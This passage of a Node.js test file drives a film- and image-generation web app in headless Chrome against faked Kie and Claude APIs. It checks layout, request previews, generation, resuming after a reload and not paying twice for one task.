// Runs the real site in headless Chrome against a pretend Kie and Claude. Nothing is sent or paid.
//   node browser-test.mjs                    everything, opened as a file and served over http, side by side
//   node browser-test.mjs video-generate     only the tests whose name holds this text
//   --file | --http   one of the two only        --shots   also save pictures of the page (it prints where)
import http from 'node:http';
import os from 'node:os';
import path from 'node:path';
import { readFileSync, existsSync, mkdirSync, writeFileSync } from 'node:fs';
import { pathToFileURL } from 'node:url';
import { ROOT, SCRIPTS } from './load.mjs';
import { startChrome, sleep } from './chrome.mjs';
import { FakeKie, png } from './fake-kie.mjs';
import { makeClip } from './clip.mjs';
import { makeMp4 } from './mp4.mjs';

const args = process.argv.slice(2);
const wanted = args.filter(a => !a.startsWith('--'));
const SHOTS = args.includes('--shots') && path.join(os.tmpdir(), 'kie-test-shots');
const AT_ONCE = 4;

// runs in the page before the app: saved keys, a record of the toasts, and shorter waits between polls
const PREPARE = `
  try { if (!localStorage.getItem('key')) { localStorage.setItem('key', '"kie-test"'); localStorage.setItem('anthropic_key', '"claude-test"'); } } catch {}
  window.testToasts = [];
  new MutationObserver(list => { for (const m of list) if (m.target.id === 'toastStack') for (const n of m.addedNodes) testToasts.push(n.textContent.trim()); })
    .observe(document, { childList: true, subtree: true });
  { const real = window.testSetTimeout = window.setTimeout; window.setTimeout = (fn, ms, ...rest) => real(fn, ms >= 400 ? ms / 20 : ms, ...rest); }
`;

const assert = (ok, message) => { if (!ok) throw new Error(message); };
const same = (got, want, what) => assert(JSON.stringify(got) === JSON.stringify(want), `${what}: got ${JSON.stringify(got)?.slice(0, 300)}, expected ${JSON.stringify(want)?.slice(0, 300)}`);

// `beside`: a page that is open already; the new one is a second tab of the same browser
async function openPage(chrome, base, clip, beside = null) {
  const kie = beside?.kie || new FakeKie(), errors = beside?.errors || [], dialogs = [], asked = [];
  kie.video = clip;
  let expectErrors = false;
  const problem = text => { if (!(expectErrors && /Failed to load resource/.test(text))) errors.push(text); };
  // the fake answers the page, and also the sandboxed frames in it
  const intercept = async frame => {
    try {
      await tab.send('Fetch.enable', { patterns: [{ urlPattern: 'https://*' }] }, frame);
      await tab.send('Target.setAutoAttach', { autoAttach: true, waitForDebuggerOnStart: true, flatten: true }, frame);
    } catch (e) { if (!/session|closed|wasn't found/i.test(e.message)) errors.push('fake Kie: ' + e.message); }
  };
  const tab = await chrome.page(async (method, p, frame) => {
    if (method === 'Fetch.requestPaused') {
      try {
        let { postData } = p.request;
        if (postData === undefined && p.request.hasPostData) postData = Buffer.concat((p.request.postDataEntries || []).map(e => Buffer.from(e.bytes || '', 'base64'))).toString();
        const a = kie.answer({ method: p.request.method, url: p.request.url, postData });
        if (a.hold) return;   // the page waits for an answer that never comes
        if (a.drop) return await tab.send('Fetch.failRequest', { requestId: p.requestId, errorReason: 'ConnectionReset' }, frame);
        await tab.send('Fetch.fulfillRequest', {
          requestId: p.requestId, responseCode: a.status, body: a.body.toString('base64'),
          responseHeaders: [['Content-Type', a.type], ['Access-Control-Allow-Origin', '*'], ['Access-Control-Allow-Headers', '*, Authorization'], ['Access-Control-Allow-Methods', '*']].map(([name, value]) => ({ name, value }))
        }, frame);
      } catch (e) { if (!/session|closed|Invalid InterceptionId/i.test(e.message)) errors.push('fake Kie: ' + e.message); }
    } else if (method === 'Target.attachedToTarget') {
      await intercept(p.sessionId);
      tab.send('Runtime.runIfWaitingForDebugger', {}, p.sessionId).catch(() => {});
    } else if (method === 'Runtime.exceptionThrown') problem('exception: ' + (p.exceptionDetails.exception?.description || p.exceptionDetails.text));
    else if (method === 'Runtime.consoleAPICalled' && p.type === 'error') problem('console.error: ' + p.args.map(x => x.value ?? x.description).join(' '));
    else if (method === 'Log.entryAdded' && p.entry.level === 'error') problem(`${p.entry.text} ${p.entry.url || ''}`);
    else if (method === 'Page.javascriptDialogOpening') { dialogs.push(p.type); asked.push(p.message); tab.send('Page.handleJavaScriptDialog', { accept: true }).catch(() => {}); }
  }, beside?.context);
  for (const d of ['Page', 'Runtime', 'Log', 'DOM']) await tab.send(d + '.enable');
  await intercept();
  await tab.send('Page.addScriptToEvaluateOnNewDocument', { source: PREPARE });

  const p = {
    kie, errors, dialogs, asked, base, send: tab.send, close: tab.close, context: tab.context,
    secondTab: () => openPage(chrome, base, clip, p),
    expectErrors: () => { expectErrors = true; },   // for tests that make Kie answer badly on purpose
    async js(expression) {
      const r = await tab.send('Runtime.evaluate', { expression, awaitPromise: true, returnByValue: true, userGesture: true });
      if (r.exceptionDetails) throw new Error(`in the page: ${r.exceptionDetails.exception?.description || r.exceptionDetails.text}`);
      return r.result.value;
    },
    async until(expression, what, ms = 10000) {
      for (const end = Date.now() + ms; Date.now() < end; await sleep(40)) if (await p.js(expression).catch(() => false)) return;
      throw new Error(`waited ${ms / 1000} s for: ${what}. Last messages: ${JSON.stringify((await p.js('testToasts.slice(-3)').catch(() => [])))}`);
    },
    async load() {
      await tab.send('Page.navigate', { url: base + 'index.html' });
      await p.ready();
    },
    async reload() {
      await p.js('window.oldPage = true');
      await tab.send('Page.reload');
      await p.until('!window.oldPage', 'the page to reload');
      await p.ready();
    },
    ready: () => p.until(`document.readyState === 'complete' && typeof agentState === 'object' && !!db && !!agentState.db`, 'the app to start'),
    // a real mouse click, so a button that stays covered or off screen fails the test
    async click(selector, times = 1) {
      const find = `(() => {
        const el = document.querySelector(${JSON.stringify(selector)});
        if (!el) return 'is not on the page';
        el.scrollIntoView({ block: 'center' });
        const r = el.getBoundingClientRect(), x = r.x + r.width / 2, y = r.y + r.height / 2;
        const top = document.elementFromPoint(x, y);
        if (!r.width) return 'is hidden';
        if (el.disabled) return 'is disabled';
        // the same element in the same place as at the last look: a list that is just being drawn swallows a click
        const still = window.testAim?.el === el && window.testAim.x === x && window.testAim.y === y;
        window.testAim = { el, x, y };
        if (!still) return 'is moving';
        return top && (el.contains(top) || top.contains(el)) ? { x, y } : 'is covered by ' + (top ? top.tagName + '#' + top.id + '.' + top.className + ' ' + top.outerHTML.slice(0, 120) : 'nothing (off screen)');
      })()`;
      let at = await p.js(find);
      for (let i = 0; i < 40 && /covered by DIV#\.toast|is moving/.test(at); i++) { await sleep(at === 'is moving' ? 20 : 50); at = await p.js(find); }
      assert(typeof at === 'object', `${selector} ${at}`);
      for (let i = 1; i <= times; i++) for (const type of ['mousePressed', 'mouseReleased']) await tab.send('Input.dispatchMouseEvent', { type, ...at, button: 'left', clickCount: i });
    },
    async type(id, text) {
      await p.js(`$('${id}').value = ''; $('${id}').focus()`);
      await tab.send('Input.insertText', { text });
    },
    async size(width, height, mobile) {
      await tab.send('Emulation.setDeviceMetricsOverride', { width, height, deviceScaleFactor: 1, mobile });
      await sleep(80);
    },
    async shot(name) {
      if (!SHOTS) return;
      mkdirSync(SHOTS, { recursive: true });
      const { data } = await tab.send('Page.captureScreenshot', { format: 'png' });
      writeFileSync(path.join(SHOTS, name + '.png'), Buffer.from(data, 'base64'));
    }
  };
  await p.size(1366, 860, false);
  try { await p.load(); }
  catch (e) { await p.close(); throw new Error([e.message, ...errors].join('\n     x ')); }
  kie.imageModels = new Set(await p.js('MODELS.flatMap(m => [m.t2i, m.i2i]).filter(Boolean)'));
  return p;
}

const preview = async (p, button, box) => { await p.click('#' + button); return JSON.parse(await p.js(`$('${box}').textContent`)); };
const showButton = (p, id) => p.js(`(() => { for (let e = $('${id}'); e; e = e.parentElement) if (e.tagName === 'DETAILS') e.open = true; })()`);

/* the list of characters */
const CAST = 'Meena: 27, mustard kurta\nKavitha: 45, grey hair\nRavi: 30, black shirt';
const POSES = ['front', 'side', 'full'];
async function openList(p, text = CAST, poses = POSES) {
  await p.click('[data-mode="character"]');
  await p.click('#charManyBtn');
  await p.click('#sheetPasteBtn');
  await p.type('sheetBoxText', text);
  await p.click('#sheetBoxGo');
  for (const [i, id] of POSES.entries()) {
    const box = `#sheetPoseTicks label:nth-child(${i + 1}) input`;
    if (await p.js(`document.querySelector('${box}').checked`) !== poses.includes(id)) await p.click(box);
  }
}
const tile = (row, pose) => `.sheet-row:nth-child(${row}) .sheet-pic:nth-child(${pose})`;
const listDone = p => p.until('!sheetRunner', 'the list to end', 20000);
const label = p => p.js(`$('goLabel').textContent`);
const picStates = p => p.js(`[...document.querySelectorAll('#sheetRows .sheet-row')].map(r => [...r.querySelectorAll('.sheet-pic')].map(x => x.className.split(' ')[1]).join(' '))`);
// the pictures every character has, in their order
const castPictures = p => p.js(`Object.fromEntries([...state.chars].sort((a, b) => a.name < b.name ? -1 : 1).map(c => [c.name, c.refs.map(r => r.sheet?.split('/')[2] || 'own')]))`);

/* the film */
const filePart = name => `new File([Uint8Array.from(atob('${png().toString('base64')}'), c => c.charCodeAt(0))], '${name}', { type: 'image/png' })`;
// types into (or chooses in) the field with this label, inside `scope`
async function field(p, scope, label, value) {
  const how = await p.js(`(() => {
    const box = [...document.querySelectorAll(${JSON.stringify(scope + ' .film-field')})].find(x => x.querySelector('.film-label').textContent.startsWith(${JSON.stringify(label)}));
    const input = box?.querySelector('input, textarea, select');
    if (!input) return 'missing';
    input.focus();
    if (input.tagName !== 'SELECT' && input.type !== 'range') { input.select(); return 'type'; }
    input.value = input.tagName === 'SELECT' ? [...input.options].find(o => o.text.startsWith(${JSON.stringify(String(value))}))?.value : ${JSON.stringify(String(value))};
    input.dispatchEvent(new Event(input.tagName === 'SELECT' ? 'change' : 'input', { bubbles: true }));
    return input.value === '' && ${JSON.stringify(String(value))} !== '' && input.selectedIndex < 0 ? 'no such choice' : 'chosen';
  })()`);
  assert(['type', 'chosen'].includes(how), `the field "${label}" in ${scope}: ${how}`);
  if (how === 'type') await p.send('Input.insertText', { text: String(value) });
}
// presses the button with this text (or label), inside `scope`
async function press(p, scope, text) {
  const found = await p.js(`(() => {
    document.querySelectorAll('[data-press]').forEach(x => delete x.dataset.press);
    const b = [...document.querySelectorAll(${JSON.stringify(scope + ' button')})].find(x => x.textContent.trim() === ${JSON.stringify(text)} || x.getAttribute('aria-label') === ${JSON.stringify(text)});
    if (b) b.dataset.press = '1';
    return !!b;
  })()`);
  assert(found, `no button "${text}" in ${scope}`);
  await p.click('[data-press]');
}
const filmSaved = p => p.until(`filmReady && !filmState.dirty.size && !filmState.writing.length && $('filmSaved').textContent.startsWith('Saved')`, 'the film to be saved');
const stored = (p, store) => p.js(`filmGetAll('${store}')`);
const openFilmTab = async p => { await p.until('filmReady', 'the films to be read'); await p.click('.studio-btn[data-studio="film"]'); };
async function addTo(p, shelf, name) {
  const box = `.film-shelf:nth-child(${shelf})`;
  await p.js(`document.querySelector('${box} .film-add input').focus()`);
  await p.send('Input.insertText', { text: name });
  const before = await p.js(`document.querySelectorAll('${box} .film-cards > *').length`);
  await press(p, box, '+ Add');
  await p.until(`document.querySelectorAll('${box} .film-cards > *').length === ${before + 1}`, name + ' in the library');
}
const upload = (p, scope, name) => p.js(`(() => {
  const input = document.querySelector(${JSON.stringify(scope + ' .film-pics input')}), files = new DataTransfer();
  files.items.add(${filePart(name)});
  input.files = files.files;
  input.dispatchEvent(new Event('change'));
})()`);
// a film with a person in two outfits, a place with two views, a thing, and one scene
async function smallFilm(p, title = 'Missed call') {
  await openFilmTab(p);
  await p.click('#filmNewBtn');
  await field(p, '.film-setup', 'Title', title);
  await press(p, '.film-tabs', 'Library: people, places, things');
  await addTo(p, 1, 'Meena');
  await press(p, '.film-shelf:nth-child(1)', '+ Outfit');
  await field(p, '.film-sub', 'Name', 'Wedding');
  await upload(p, '.film-sub', 'saree.png');
  await p.until('filmState.film.cast[0].outfits[1].refs.length === 1', 'the picture of the outfit');
  await addTo(p, 2, 'Living room');
  await press(p, '.film-shelf:nth-child(2)', '+ View');
  await field(p, '.film-shelf:nth-child(2) .film-sub', 'Name', 'Wide');
  await field(p, '.film-shelf:nth-child(2) .film-sub', 'Light', 'night, one lamp');
  await addTo(p, 3, 'Phone');
  await press(p, '.film-tabs', 'Scenes and shots');
  await press(p, '.film-episode', '+ Scene');
  await field(p, '.film-scene-body', 'Title', 'The phone rings');
  await field(p, '.film-scene-body', 'Place', 'Living room');
  await field(p, '.film-scene-body', 'Time', 'night');
}
const card = n => `.film-shot:nth-child(${n})`;

/* the clips of a film */
// gives the open scene these shots; without people, so that a clip can be made from the words.
// Claude's own look at a new clip is switched off, unless a test is about it (`look`)
const filmShots = (p, list, look = false) => p.js(`(() => {
  const scene = filmState.episode.scenes[0];
  if (!${look}) { filmState.film.autoCheck = false; filmTouch(filmState.film); }
  for (const fields of ${JSON.stringify(list)}) scene.shots.push(Object.assign(filmNewShot(), fields));
  filmTouch(filmState.episode);
  filmRender();
})()`);
const takes = p => p.js(`filmState.episode.scenes[0].takes`);
const takeIs = (p, n, state) => p.until(`filmState.episode.scenes[0].takes[${n}]?.state === '${state}'`, `take ${n + 1} to be ${state}`, 20000);
// opens the box of the clip below shot n, and presses its button
async function makeDraft(p, n, button = '.film-send') {
  await p.click(`${card(n)} .film-open-editor`);
  await p.click(`${card(n)} ${button}`);
}
const sendAgain = (p, more = '') => p.js(`(() => { const scene = filmState.episode.scenes[0];
  return Promise.race([filmSend({ filmId: filmState.film.id, episodeId: filmState.episode.id, sceneId: scene.id, shotIds: [scene.shots[0].id] ${more} }).then(r => r.error || ''),
    new Promise(resolve => testSetTimeout(() => resolve('it was taken'), 3000))]); })()`);

/* pictures of the Library through the Image Studio */
const shelf = n => `.film-shelf:nth-child(${n})`;
// name, what is said beside it, ticked
const pictureLines = (p, n) => p.js(`[...document.querySelectorAll('${shelf(n)} .film-make-line')].map(l => [l.children[1].textContent, l.children[2].textContent, l.firstChild.checked])`);
const pictureComposer = p => p.js(`[$('imgWorkspace').hidden, state.mode, state.charMany, state.modelKey, chosenOf().aspect_ratio, chosenOf().resolution, $('varCount').value]`);
const openLibrary = async p => { await openFilmTab(p); await press(p, '.film-tabs', 'Library: people, places, things'); };
// the film is saved first, so the Image tab comes a moment later
async function pressSend(p, n) {
  await press(p, shelf(n), 'Send to the Image tab');
  await p.until(`!$('imgWorkspace').hidden`, 'the Image tab');
}
async function sendPictures(p, n) {
  await press(p, shelf(n), 'Make pictures');
  await pressSend(p, n);
}

/* the edit package */
// every file of the open film's folder, with the words of the text files
const packFiles = p => p.js(`(async () => {
  const out = {}, walk = async (dir, path) => {
    for await (const [name, handle] of dir.entries()) {
      if (handle.kind === 'directory') await walk(handle, path + name + '/');
      else { const file = await handle.getFile(); out[path + name] = { size: file.size, at: file.lastModified, text: /[.](xml|srt|csv|txt)$/.test(name) ? await file.text() : '' }; }
    }
  };
  let dir = await navigator.storage.getDirectory();
  for (const name of ['films', filmState.film.folder]) dir = await dir.getDirectoryHandle(name);
  await walk(dir, '');
  return out;
})()`);
// Players of clips still load after a reload and move the page under the mouse, so the button has to stand still
// first. The handler of a click can run a moment after it, and the list fills after the dialog opens, which moves
// the buttons of the dialog: `ready` is what its status says when that is done.
async function openPack(p, button, ready = /shots?,/) {
  await p.js(`new Promise(done => { let last, same = 0; const look = () => { const y = document.querySelector('${button}').getBoundingClientRect().y;
    same = y === last ? same + 1 : 0; last = y; same < 8 ? testSetTimeout(look, 100) : done(); }; look(); })`);
  // under load the page can still move between the press and the release; then the press is made again, as a user would
  for (let i = 0; i < 3; i++) {
    await p.click(button);
    if (await p.until(`!!document.querySelector('.film-package[open]')`, 'the dialog', 3000).then(() => true, () => false)) break;
  }
  await p.until(`${ready}.test(document.querySelector('.film-package[open] .film-package-status')?.textContent)`, 'the dialog');
}
const packStatus = p => p.js(`document.querySelector('.film-package-status').textContent`);
const packEnd = p => p.until(`/^(Written|Not finished|Stopped|[0-9]+ packages)/.test(document.querySelector('.film-package-status').textContent)`, 'the writing to end', 30000);
async function writePack(p) {
  await p.js(`document.querySelector('.film-package-status').textContent = ''`);
  await p.click('.film-package-write');
  await packEnd(p);
  return packStatus(p);
}
async function closePack(p) {
  await p.click('.film-package-close');
  await p.until(`!document.querySelector('.film-package')`, 'the dialog to close');
}

/* a script, and what the fake Claude makes of it */
const SCRIPT = `MISSED CALL

INT. LIVING ROOM - NIGHT
Meena sits on the sofa. The phone rings.

MEENA
(low)
Yaaru ithu?

RAVI (V.O.)
Naan dhaan, Akka.

EXT. STREET - NIGHT
Ravi runs in the rain.

${Array.from({ length: 15 }, (_, i) => `INT. ROOM ${i + 3} - DAY\nMeena waits in room ${i + 3}.`).join('\n\n')}`;
const FOUND = {
  title: 'Missed call', logline: 'A nurse gets a call from her brother.',
  cast: [
    { name: 'Meena', script_names: ['MEENA'], who: 'A nurse.', looks: '27, long black hair, mustard kurta.', invented: false, sound: 'Low and tired.', outfits: [{ name: 'Wedding', description: 'A red silk saree.' }] },
    { name: 'Ravi', script_names: ['RAVI'], who: 'Her brother.', looks: '30, thin.', invented: true, sound: '', outfits: [] }],
  places: [{ name: 'Living room', description: 'Small, green walls.', layout: 'Door on the right wall, sofa in the middle.' }, { name: 'Street', description: 'Narrow.', layout: 'Shops on both sides.' }],
  props: [{ name: 'Phone', description: 'Black, a cracked corner.' }],
  scenes: SCRIPT.split('\n').map((text, i) => ({ text, first_line: i + 1 })).filter(x => /^(INT|EXT)\./.test(x.text)).map(x => ({ title: x.text.slice(5).split(' - ')[0].toLowerCase(), first_line: x.first_line }))
};
const sceneFacts = (...numbers) => ({ scenes: numbers.map(number => ({
  number, place: number === 2 ? 'Street' : 'Living room', light: 'one lamp', time: 'night', summary: `Summary ${number}.`, turn: `Turn ${number}.`, sides: 'Meena left, door right.', cast: [{ name: 'Meena', outfit: number === 1 ? 'Wedding' : 'Usual' }]
})) });
const range = (from, to) => Array.from({ length: to - from + 1 }, (_, i) => from + i);
const madeShot = more => ({
  seconds: 4, job: 'question', in_script: true, action: 'The phone rings.', acting: 'She does not move.', framing: 'Close-up', camera: 'Still', sound: 'A phone on wood', dialogue: [], viewer_question: 'Who calls?', tension: 5,
  cast: ['Meena'], props: ['Phone'], view: 'Wide', side: 'wide', frame_prompt: 'Meena on the sofa, the phone in front of her.', ends: 'Meena sits, her hands empty.', ...more
});
const spokenLine = more => ({ speaker: 'Meena', line: 'யாரு இது?', original: 'Yaaru ithu?', language: 'Tamil', delivery: 'low', on_screen: true, suggestion: '', ...more });
const FIRST_SHOTS = { shots: [
  madeShot({ action: 'Meena sits. The phone rings.' }),
  madeShot({ framing: 'Medium', dialogue: [spokenLine({ suggestion: 'யாருங்க?' })], tension: 6 }),
  madeShot({ framing: 'Wide', job: 'reaction', in_script: false, action: 'Her hand closes.', view: 'Toward the door', side: 'right', tension: 7, dialogue: [spokenLine({ speaker: 'RAVI (V.O.)', line: 'நான்தான், அக்கா.', original: 'Naan dhaan, Akka.', on_screen: false })] })
] };
const answers = (p, ...list) => { p.kie.claudeReplies = list.map(x => x.hold || x.status || x.blocks ? x : [JSON.stringify(x)]); };
const claudeDone = (p, what) => p.until('!filmWork.run', what);
// a new film with a script in its box
async function scriptFilm(p, text = SCRIPT) {
  await openFilmTab(p);
  await p.click('#filmNewBtn');
  await field(p, '.film-script', 'The script', text);
  await p.until(`$('filmClaudeBar').offsetHeight > 0 && document.querySelector('.film-script-note').textContent.includes('word')`, 'the count of words');
}
// structured outputs refuse a schema with anything else
function checkSchema(schema, at = 'schema') {
  const allowed = { object: ['type', 'properties', 'required', 'additionalProperties'], array: ['type', 'items'], string: ['type', 'enum'], integer: ['type'], number: ['type'], boolean: ['type'] }[schema.type];
  assert(allowed && Object.keys(schema).every(k => allowed.includes(k)), `${at}: ${JSON.stringify(schema).slice(0, 120)}`);
  if (schema.type === 'array') checkSchema(schema.items, at + '[]');
  if (schema.type !== 'object') return;
  same([schema.additionalProperties, schema.required], [false, Object.keys(schema.properties)], at);
  for (const [k, v] of Object.entries(schema.properties)) checkSchema(v, `${at}.${k}`);
}

/* ---------- the tests ---------- */
const TESTS = {
  // every script runs, both studios and the agent open, and nothing sticks out sideways on a computer or a phone
  async 'screens'(p) {
    same(await p.js(`document.scripts.length`), SCRIPTS.length, 'script tags on the page');
    for (const [size, w, h, mobile] of [['computer', 1366, 860, false], ['phone', 412, 915, true]]) {
      await p.size(w, h, mobile);
      for (const [studio, place] of [['image', 'imgWorkspace'], ['video', 'vidWorkspace'], ['film', 'filmWorkspace']]) {
        await p.click(`.studio-btn[data-studio="${studio}"]`);
        same(await p.js(`['imgWorkspace', 'vidWorkspace', 'filmWorkspace'].filter(id => !$(id).hidden)`), [place], `what is open in the ${studio} studio`);
        assert(await p.js('document.documentElement.scrollWidth') <= w, `${studio} studio is wider than the ${size} screen`);
        await p.shot(`${size}-${studio}`);
      }
      // the list of characters, with long words in it
      await p.click('.studio-btn[data-studio="image"]');
      if (!mobile) {
        await openList(p, CAST + '\nVenkatanarasimharajuvaripeta Subramaniam: ' + 'averyveryverylongwordwithoutanyspace'.repeat(4));
        await p.click('#go');
        await listDone(p);
        await p.js(`Object.assign(sheet.rows[1].pics.side, { tries: 2, done: false }); Object.assign(sheet.rows[2].pics.full, { tries: 2, done: false }); sheet.why = 'Stopped.'; sheetAddRow(); sheet.rows.at(-1).notes = 'no name yet';
          putJob({ id: 'job_x', studio: 'image', createdAt: 1, taskIds: [], ready: [], unsure: 1, lastError: 'server trouble', entry: { sheet: sheetTag(sheet.rows[1], sheet.poses[1], 2), modelName: 'x' } }); sheetRender()`);
      } else await p.js(`setMode('character'); setCharMany(true)`);
      for (const place of ['.sheet-row:nth-child(1)', '.sheet-row:nth-child(2)', '.sheet-row:nth-child(3)', '#sheetWhy', '#sheetStyles']) {
        await p.js(`document.querySelector('${place}').scrollIntoView({ block: 'center' })`);
        if (SHOTS) await sleep(500);
        await p.shot(`${size}-list-${place.replace(/\W/g, '')}`);
      }
      const out = await p.js(`[...document.querySelectorAll('#charMany *:not(img), .composer-footer *')].filter(el => el.getClientRects().length && (el.getBoundingClientRect().right > ${mobile ? w : 428} + 0.5 || el.scrollWidth > el.clientWidth + 1 && getComputedStyle(el).overflowX === 'visible' && getComputedStyle(el).display !== 'inline')).map(el => el.tagName + '.' + el.className + '#' + el.id).slice(0, 5)`);
      same(out, [], `parts of the list that stick out on the ${size}`);
      await p.js(`setCharMany(false); setMode('simple')`);

      await p.click('#agentOpenBtn');
      assert(await p.js(`!$('agentPanel').hidden`), 'the agent panel did not open');
      assert(await p.js('document.documentElement.scrollWidth') <= w, `the agent panel is wider than the ${size} screen`);
      // messages leave the Send button free
      await p.js(`toast('A message that is as long as the ones the app really shows, over two lines or more.', 'ok', 60000)`);
      await sleep(250);
      same(await p.js(`(() => { const a = $('toastStack').getBoundingClientRect(), b = $('agentSendBtn').getBoundingClientRect(); return a.left < b.right && a.right > b.left && a.top < b.bottom && a.bottom > b.top; })()`), false, 'the message covers the Send button on the ' + size);
      await p.shot(`${size}-agent`);
      await p.js(`agentClose(); document.querySelectorAll('.toast').forEach(x => x.remove())`);
    }
  },

  // every model can be picked, draws its options, and gives a request to preview
  async 'models'(p) {
    const bad = await p.js(`(async () => {
      const bad = [];
      const tryModel = (studio, m, select, box, drawn, button, out, find) => {
        try {
          select(m.key);
          const shown = drawn(m);
          if ($(box).querySelectorAll('input, select, textarea').length < shown) bad.push(studio + ' ' + m.key + ': ' + shown + ' options expected');
          $(button).click();
          if (!find(JSON.parse($(out).textContent))) bad.push(studio + ' ' + m.key + ': no model id in the preview');
        } catch (e) { bad.push(studio + ' ' + m.key + ': ' + e.message); }
      };
      for (const m of MODELS) tryModel('image', m, selectModel, 'opts', m => resolveImage(m, chosenOf(), 0).view.filter(v => v.on).length, 'previewPayloadBtn', 'payloadPreview', x => JSON.stringify(x).includes('"model"'));
      setActiveStudio('video');
      for (const m of VIDEO_MODELS) tryModel('video', m, selectVidModel, 'vidOpts', m => resolveVideo(m, vidChosen(), vidState.slots).view.filter(v => v.on).length, 'vidPreviewPayloadBtn', 'vidPayloadPreview', x => x.payload.model);
      return bad;
    })()`);
    same(bad, [], 'models with a problem');
  },

  async 'image-generate'(p) {
    await p.type('prompt', 'A red kite over the sea');
    await showButton(p, 'previewPayloadBtn');
    const shown = await preview(p, 'previewPayloadBtn', 'payloadPreview');
    await p.click('#go', 2);   // a double click must not pay twice
    await p.until('state.hist.length === 1', 'the picture in history');
    same(p.kie.created.length, 1, 'paid tasks');
    same(p.kie.created[0], shown.payload || shown, 'the request sent, compared with the preview');
    same(await p.js(`state.hist[0].outputs.map(o => o.cached)`), [true], 'saved on this device');
    await p.reload();
    same(await p.js(`[state.hist.length, state.hist[0].prompt, loadJobs().length]`), [1, 'A red kite over the sea', 0], 'history after a reload');
    await p.until(`!!document.querySelector('#history .hist-card img')?.naturalWidth`, 'the saved picture on its card');
  },

  async 'video-generate'(p) {
    await p.click('.studio-btn[data-studio="video"]');
    await p.js(`selectVidModel('veo31_gen')`);
    await p.js(`addFilesToVidSlot('firstFrame', [new File([Uint8Array.from(atob('${png().toString('base64')}'), c => c.charCodeAt(0))], 'start.png', { type: 'image/png' })], 'image')`);
    same(p.kie.uploads.length, 1, 'uploads');
    await p.type('vidPrompt', 'The kite dives toward the water');
    await p.click('#vidGo', 2);
    await p.until('vidState.hist.length === 1', 'the video in history');
    same(p.kie.created.length, 1, 'paid tasks');
    const { model, input } = p.kie.created[0];
    same([model, input.prompt, input.image_urls], ['veo-3-1', 'The kite dives toward the water', [p.kie.uploads[0].link]], 'the request');
    await p.reload();
    const size = await p.js(`(async () => {
      const v = document.createElement('video');
      v.muted = true;
      v.src = URL.createObjectURL(await getBlobRecord(vidState.hist[0].outputs[0].blobId));
      await new Promise((ok, no) => { v.onloadeddata = ok; v.onerror = () => no(new Error('the saved video does not play')); });
      v.currentTime = 1.5;
      await new Promise(ok => { v.onseeked = ok; });
      return [v.videoWidth, v.videoHeight, v.duration, v.currentTime];
    })()`);
    same(size, [160, 90, 2, 1.5], 'width, height, length and place after a jump in the saved video');
  },

  // closing the page while Kie works must lose nothing and pay nothing twice
  async 'resume-after-reload'(p) {
    p.kie.finish = false;
    await p.click('.studio-btn[data-studio="video"]');
    await p.type('vidPrompt', 'Slow rain on glass');
    await p.click('#vidGo');
    await p.until('loadJobs().some(j => j.taskIds.length)', 'the task to be remembered');
    await p.reload();
    await p.until('activeJobs.size === 1', 'the job to be picked up again');
    same(await p.js('vidState.hist.length'), 0, 'history before Kie finished');
    p.kie.finish = true;
    await p.until('vidState.hist.length === 1 && !loadJobs().length', 'the result after the reload');
    same([p.kie.created.length, await p.js('vidState.hist[0].prompt')], [1, 'Slow rain on glass'], 'paid tasks and prompt');
  },

  // the page closes after a request has left and before Kie answers: the task may exist
  async 'refresh-sending'(p) {
    for (const [studio, box, button, hist, text] of [['image', 'prompt', 'go', 'state.hist', 'A copper bell'], ['video', 'vidPrompt', 'vidGo', 'vidState.hist', 'The bell swings']]) {
      const paid = p.kie.created.length, grid = studio === 'image' ? '#history' : '#vidHistory';
      await p.click(`.studio-btn[data-studio="${studio}"]`);
      await p.type(box, text);
      p.kie.holdAnswers = 1;
      p.dialogs.length = 0;
      await p.click('#' + button);
      for (let i = 0; i < 100 && p.kie.created.length === paid; i++) await sleep(40);
      await p.reload();
      same(p.dialogs, ['beforeunload'], 'the question before leaving');
      await p.until(`!!document.querySelector('${grid} .claim-btn')`, 'the card of the request that got no answer');
      await sleep(300);
      same([p.kie.created.length - paid, await p.js('loadJobs().length')], [1, 1], `${studio}: requests, records`);
      await p.shot('not-known-' + studio);
      // a wrong ID changes nothing
      await p.js(`document.querySelector('${grid} .claim-id').value = 'task-999'`);
      p.expectErrors();
      await p.click(grid + ' .claim-btn');
      await p.until(`testToasts.some(t => t.includes('no such task'))`, 'the message about a wrong ID');
      same(await p.js('loadJobs()[0].unsure'), 1, 'the record after a wrong ID');
      await p.js(`document.querySelector('${grid} .claim-id').value = ' task-${p.kie.created.length} '`);
      await p.click(grid + ' .claim-btn');
      await p.until(`${hist}.length === 1 && !loadJobs().length`, 'the result that was found');
      same([p.kie.created.length - paid, await p.js(`${hist}[0].prompt`)], [1, text], `${studio}: paid tasks and prompt`);
    }
    // two of three variations were answered: those are collected, the third gets a card
    await p.click('.studio-btn[data-studio="image"]');
    await p.type('prompt', 'Three bells');
    await p.js('setVariationCount(3)');
    p.kie.holdAnswers = 1;
    const paid = p.kie.created.length;
    await p.click('#go');
    await p.until('loadJobs()[0]?.taskIds.length === 2', 'two of three answers');
    await p.reload();
    await p.until('state.hist.length === 2', 'the two pictures');
    same([await p.js('state.hist[0].outputs.length'), await p.js('loadJobs().map(j => [j.unsure, j.taskIds.length])'), p.kie.created.length - paid], [2, [[1, 0]], 3], 'pictures, card of the third, paid tasks');
    await p.click('#history .drop-btn');
    await p.until('!loadJobs().length', 'the card to go');
    await p.reload();
    await sleep(200);
    same([await p.js('loadJobs().length'), p.kie.created.length - paid], [0, 3], 'records and paid tasks after removing the card');
  },

  // a plan step whose sending was cut off is not sent again by "Continue"
  async 'refresh-plan'(p) {
    p.kie.claudeReplies = [[{ name: 'propose_plan', input: { title: 'One', steps: [{ type: 'image', label: 'Still', model_key: 'nb3', prompt: 'A lighthouse at night' }] } }], ['Press the button.']];
    await p.click('#agentOpenBtn');
    await p.type('agentInput', 'plan');
    await p.click('#agentSendBtn');
    await p.until(`!agentState.busy && !!document.querySelector('.agent-plan-run')`, 'the plan');
    p.kie.holdAnswers = 1;
    await p.click('.agent-plan-run');
    for (let i = 0; i < 100 && !p.kie.created.length; i++) await sleep(40);
    await p.reload();
    await p.until('loadJobs()[0]?.unsure === 1', 'the unsure record');
    await p.click('#agentOpenBtn');
    await p.until(`document.querySelector('.agent-step')?.textContent.includes('may exist on Kie')`, 'the reason on the step');
    await p.click('.agent-plan-run');
    await p.until('!agentRunner', 'the run to end');
    await sleep(200);
    same(p.kie.created.length, 1, 'paid tasks after pressing the plan button again');
